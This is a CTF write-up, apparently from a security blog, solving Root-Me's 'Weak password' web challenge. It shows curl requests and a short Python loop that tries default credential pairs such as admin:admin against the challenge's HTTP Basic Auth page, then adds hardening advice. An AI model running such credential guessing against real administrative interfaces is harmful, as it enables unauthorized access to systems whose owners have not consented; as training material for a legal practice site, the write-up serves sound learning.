---
title: "[Root-Me] Web - Weak password"
date: 2026-12-21 13:20:00 +0100
categories: [Web, Root-Me]
tags: [root-me, web, web-server, http, basic-auth, default-credentials, curl]
image:
  path: /assets/post/root-me/icon.svg
  alt: Root-Me Logo
---

A write-up for the **Weak password** challenge from [Root-Me](https://www.root-me.org/en/Challenges/Web-Server/Weak-password) (Web - Server category).

## Weak password

**Goal**  
Accessing the challenge (`http://challenge01.root-me.org/web-serveur/ch3/`) triggers an **HTTP Basic Authentication** prompt (`401 Unauthorized` with `WWW-Authenticate: Basic`). Our goal is to identify the default/weak credentials protecting the administration interface.

**Tools used**
- Browser HTTP Basic Auth dialog
- `curl` / Python (`requests`) *(alternatives)*

**Solution**

1. **Inspect the authentication challenge**

   Checking the HTTP headers with `curl -I` confirms standard HTTP Basic Authentication:

   ```text
   $ curl -I -s http://challenge01.root-me.org/web-serveur/ch3/
   HTTP/1.1 401 Unauthorized
   WWW-Authenticate: Basic realm="Administration"
   ```

2. **Test common default credentials**

   Before launching any automated dictionary check, always test the most common default pairs (`admin:admin`, `admin:password`, `root:root`, `admin:123456`). Trying **`admin:admin`** succeeds immediately:

   ```text
   $ curl -s -u admin:admin http://challenge01.root-me.org/web-serveur/ch3/
   ...
   You can validate the challenge using this password!
   ```

   The server responds with `200 OK` and confirms that the password (`admin`) validates the challenge.

## Alternative Solutions

- **Browser login**: Open `http://challenge01.root-me.org/web-serveur/ch3/` and enter `admin` as both username and password in the popup dialog.
- **Automated check against a tiny default-credentials list in Python**:
  ```python
  import base64, urllib.request, urllib.error

  url = "http://challenge01.root-me.org/web-serveur/ch3/"
  for user, pwd in [("admin", "admin"), ("admin", "password"), ("root", "root")]:
      token = base64.b64encode(f"{user}:{pwd}".encode()).decode()
      req = urllib.request.Request(url, headers={"Authorization": f"Basic {token}"})
      try:
          resp = urllib.request.urlopen(req)
          print(f"[+] Valid credentials: {user}:{pwd} (HTTP {resp.status})")
          break
      except urllib.error.HTTPError:
          continue
  ```

## Security Notes

- Default credentials (`admin:admin`, `root:root`) remain one of the most common causes of unauthorized access to routers, dashboards, and internal tools.
- Enforce strong unique passwords, rate limiting / account lockout on failed attempts, and multi-factor authentication (MFA) on administrative endpoints.

## Flag

> `admin`
{: .prompt-tip }
